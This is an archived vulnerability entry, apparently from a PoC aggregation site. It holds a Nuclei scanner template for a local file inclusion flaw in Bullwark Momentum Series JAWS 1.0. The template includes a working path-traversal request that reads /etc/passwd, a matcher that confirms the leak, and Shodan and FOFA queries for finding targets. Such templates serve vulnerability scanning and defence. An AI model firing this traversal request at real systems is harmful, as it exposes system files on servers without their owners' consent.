---
title: 'bullwark-momentum-lfi: Bullwark Momentum Series JAWS 1.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Bullwark Momentum Series JAWS 1.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/bullwark-momentum-lfi.yaml
biupoc_url: https://poc.biu.life/ti/4pIL2dvokChivwUCHh2PwjqkSDEgxyeWht1InpOLsLJmk4G2Uz4Jc3JcapxkrLtpuwS0ciGxbA_B2niQVeqGA84bXm0ZaGy-TmfbKBHxFPAsvvRb4ygXudz2fEI
references:
- https://s4e.io/tools/bullwark-momentum-series-jaws-local-file-inclusion
- https://www.exploit-db.com/exploits/47773
- https://beaglesecurity.com/blog/vulnerability/bullwark-momentum-series-jaws-Directory-traversal.html
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bullwark-momentum-lfi.yaml
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
---

# bullwark-momentum-lfi: Bullwark Momentum Series JAWS 1.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4pIL2dvokChivwUCHh2PwjqkSDEgxyeWht1InpOLsLJmk4G2Uz4Jc3JcapxkrLtpuwS0ciGxbA_B2niQVeqGA84bXm0ZaGy-TmfbKBHxFPAsvvRb4ygXudz2fEI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Bullwark Momentum Series JAWS 1.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Bullwark Momentum Series JAWS 1.0 is vulnerable to local file inclusion.

## PoC

```yaml
id: bullwark-momentum-lfi

info:
  name: Bullwark Momentum Series JAWS 1.0 - Local File Inclusion
  author: pikpikcu
  severity: high
  description: Bullwark Momentum Series JAWS 1.0 is vulnerable to local file inclusion.
  reference:
    - https://www.exploit-db.com/exploits/47773
    - http://www.bullwark.net/Kategoriler.aspx?KategoriID=24 # software link
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
  metadata:
    max-request: 1
    shodan-query: Bullwark
    fofa-query: "Bullwark"
    version: Bullwark Momentum Series Web Server JAWS/1.0
  tags: lfi,edb,bullwark,vuln

http:
  - raw:
      - |
        GET /../../../../../../../../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}
        X-Requested-With: XMLHttpRequest
        Referer: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: regex
        regex:
          - "root:.*:0:0:"
# digest: 490a0046304402201a31d3412b9f3ffbd1773aa50d89c5a737c0393d6366d579a985d58d9df9232c02200c6b1d0fb6a4a7048b800ada1920fc0c93aafae1a5f8c5be87f1cef920be8ef9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bullwark-momentum-lfi-bullwark-momentum-series-jaws-1-0-local-file-inclusion.yaml`](../../pocs/2025/2025_bullwark-momentum-lfi-bullwark-momentum-series-jaws-1-0-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/bullwark-momentum-lfi.yaml
- https://s4e.io/tools/bullwark-momentum-series-jaws-local-file-inclusion
- https://www.exploit-db.com/exploits/47773
- https://beaglesecurity.com/blog/vulnerability/bullwark-momentum-series-jaws-Directory-traversal.html
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/bullwark-momentum-lfi.yaml
- https://beaglesecurity.com/blog/web-application-vulnerabilities-index.html
